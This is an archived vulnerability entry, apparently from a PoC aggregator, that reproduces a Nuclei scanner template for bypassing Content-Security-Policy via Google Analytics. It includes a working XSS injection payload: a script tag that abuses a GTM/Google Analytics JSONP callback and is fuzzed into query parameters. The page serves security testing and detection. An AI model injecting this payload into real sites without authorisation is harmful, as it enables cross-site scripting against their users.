---
title: 'google-analytics-csp-bypass: Content-Security-Policy Bypass - Google Analytics'
cve: ''
severity: 中危
type: ''
vendor: ''
product: google-analytics
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/google-analytics-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/Vj9SwGgi0rhEHLrH5lWUDptoEXHX_NzHR4yDwTaX5Oa2riiIcnufVHshrDrp2Vh7UNWzknvV8kZcEmm8mnuxRSYUx8WGXd14aUjBGEbNm-DTnriFizTqnuiZ
references:
- https://hackerone.com/reports/199779
- https://labs.detectify.com/how-to/using-google-analytics-for-data-extraction/
- https://www.humansecurity.com/tech-engineering-blog/exfiltrating-users-private-data-using-google-analytics-to-bypass-csp/
- https://raxis.com/blog/bypassing-waf-and-csp-with-google-tag-manager/
- https://joaxcar.com/blog/2024/02/19/csp-bypass-on-portswigger-net-using-google-script-resources/
- https://developers.google.com/tag-platform/security/guides/csp
- https://content-security-policy.com/examples/google-analytics/
- https://www.bounteous.com/insights/2017/07/20/using-google-analytics-and-google-tag-manager-content-security-policy/
- https://s4e.io/tools/google-analytics-content-security-policy-bypass-scanner
- https://blog.deteact.com/csp-bypass/
---

# google-analytics-csp-bypass: Content-Security-Policy Bypass - Google Analytics

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Vj9SwGgi0rhEHLrH5lWUDptoEXHX_NzHR4yDwTaX5Oa2riiIcnufVHshrDrp2Vh7UNWzknvV8kZcEmm8mnuxRSYUx8WGXd14aUjBGEbNm-DTnriFizTqnuiZ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：google-analytics
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: google-analytics-csp-bypass

info:
  name: Content-Security-Policy Bypass - Google Analytics
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,google-analytics,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "google-analytics.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: google_analytics_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://www.google-analytics.com/debug/api/vtinfo?gtm_auth=a-0uanYFkML7e3v7Vmxpwg&env_id=env-8&public_id=GTM-TWMCBFD&templates=&callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "google_analytics_csp_xss == true"
# digest: 4b0a00483046022100a21f71e3caa445c7eeefa16eb61fc0fdf82d1cb2f3ae37ff56560836a74b6b96022100bdca436e35ff31116a93faaf80b361dbf36cd070dd6e3c8df6c0e371b0005cc6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_google-analytics-csp-bypass-content-security-policy-bypass-google-analytics.yaml`](../../pocs/2025/2025_google-analytics-csp-bypass-content-security-policy-bypass-google-analytics.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/google-analytics-csp-bypass.yaml
- https://hackerone.com/reports/199779
- https://labs.detectify.com/how-to/using-google-analytics-for-data-extraction/
- https://www.humansecurity.com/tech-engineering-blog/exfiltrating-users-private-data-using-google-analytics-to-bypass-csp/
- https://raxis.com/blog/bypassing-waf-and-csp-with-google-tag-manager/
- https://joaxcar.com/blog/2024/02/19/csp-bypass-on-portswigger-net-using-google-script-resources/
- https://developers.google.com/tag-platform/security/guides/csp
- https://content-security-policy.com/examples/google-analytics/
- https://www.bounteous.com/insights/2017/07/20/using-google-analytics-and-google-tag-manager-content-security-policy/
- https://s4e.io/tools/google-analytics-content-security-policy-bypass-scanner
- https://blog.deteact.com/csp-bypass/
